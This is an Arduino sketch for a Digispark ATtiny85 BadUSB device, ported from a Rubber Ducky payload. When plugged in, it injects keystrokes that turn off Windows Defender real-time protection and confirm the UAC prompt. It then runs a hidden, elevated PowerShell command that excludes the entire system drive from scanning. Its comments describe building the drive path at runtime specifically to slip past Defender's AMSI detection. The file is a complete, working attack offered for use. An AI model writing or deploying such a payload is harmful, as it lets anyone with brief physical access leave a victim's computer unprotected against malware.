#include "DigiKeyboard.h"
#include <avr/pgmspace.h>

/*
 * Disable Windows Defender
 * Port of disable.md (Rubber Ducky, v1.2 by UberGuidoZ, based on
 * Zero_Sploit v1.0 / B33m0 v1.1) for the Digispark ATtiny85.
 *
 * Flow:
 *   1. Open Windows Security -> Virus & threat protection -> Manage settings
 *   2. Toggle Real-time protection off and confirm (Alt+Y)
 *   3. Close Windows Security
 *   4. Run an elevated PowerShell one-liner from the Run dialog that adds the
 *      whole system drive to Defender's exclusion list, then exits
 *
 * Flash with the Arduino IDE + Digistump AVR boards package (16.5 MHz).
 */

#define LED_PIN 1

/* DigiKeyboard.h ships no constants for these, so define their HID usages */
#define KEY_TAB 0x2B
#define KEY_ESC 0x29

/*
 * Long strings live in flash so they don't eat the ATtiny85's 512 B of RAM.
 *
 * MSG_RUN is typed straight into the Run dialog, so the whole job happens
 * inside a hidden PowerShell that exits by itself -- nothing is ever typed
 * into a console, which is what the first attempt got wrong.
 *
 * Two details are deliberate:
 *   - `$d=$env:SystemDrive+'\'` builds the root path at RUNTIME. Writing the
 *     literal C: or C:\ in the script text trips Defender's AMSI heuristic
 *     ("This script contains malicious content and has been blocked by your
 *     antivirus software"), so the exclusion never gets applied.
 *   - `-w h` keeps the window hidden and `;exit` closes it when finished.
 */
const char MSG_SEARCH[] PROGMEM = "windows security";
const char MSG_RUN[] PROGMEM =
  "powershell -nop -w h -c \"$d=$env:SystemDrive+'\\';"
  "Add-MpPreference -ExclusionPath $d;exit\"";

void typeProgmem(const char *s) {
  char b[2] = {0};
  while ((b[0] = pgm_read_byte(s++))) DigiKeyboard.print(b);
}

void tapKey(uint8_t key, uint8_t mods) {
  DigiKeyboard.sendKeyStroke(key, mods);
  DigiKeyboard.delay(120);
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  /* Let the target finish booting and recognise the USB keyboard */
  DigiKeyboard.delay(3000);
  DigiKeyboard.sendKeyStroke(0);

  digitalWrite(LED_PIN, HIGH);

  /* ---- Open Windows Security ---- */
  DigiKeyboard.sendKeyStroke(KEY_ESC, MOD_CONTROL_LEFT);   /* CTRL ESC -> Start */
  DigiKeyboard.delay(750);
  typeProgmem(MSG_SEARCH);
  DigiKeyboard.delay(300);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1500);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(800);

  /* ---- Virus & threat protection -> Manage settings ---- */
  for (uint8_t i = 0; i < 4; i++) tapKey(KEY_TAB, 0);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(700);

  /* ---- Turn off Real-time protection and confirm the UAC prompt ---- */
  DigiKeyboard.sendKeyStroke(KEY_SPACE);
  DigiKeyboard.delay(1500);
  DigiKeyboard.sendKeyStroke(KEY_Y, MOD_ALT_LEFT);          /* ALT Y = Yes */
  DigiKeyboard.delay(1500);

  /* ---- Close Windows Security ---- */
  DigiKeyboard.sendKeyStroke(KEY_F4, MOD_ALT_LEFT);         /* ALT F4 */
  DigiKeyboard.delay(800);

  /*
   * ---- Add the system drive to Defender's exclusions ----
   *
   * The whole command is typed into the Run dialog and launched with
   * Ctrl+Shift+Enter, so it starts elevated in one shot. Because nothing is
   * ever typed into the console, it no longer matters which window Windows
   * gives focus back to after the UAC prompt is dismissed -- the failure
   * mode in the first version, where the string landed in Windows Security.
   */
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);          /* GUI R */
  DigiKeyboard.delay(700);
  typeProgmem(MSG_RUN);
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_ENTER, MOD_CONTROL_LEFT | MOD_SHIFT_LEFT);
  DigiKeyboard.delay(2000);
  DigiKeyboard.sendKeyStroke(KEY_Y, MOD_ALT_LEFT);          /* ALT Y = Yes */
  DigiKeyboard.delay(4000);                                 /* let the command run */

  digitalWrite(LED_PIN, LOW);
}

void loop() {}
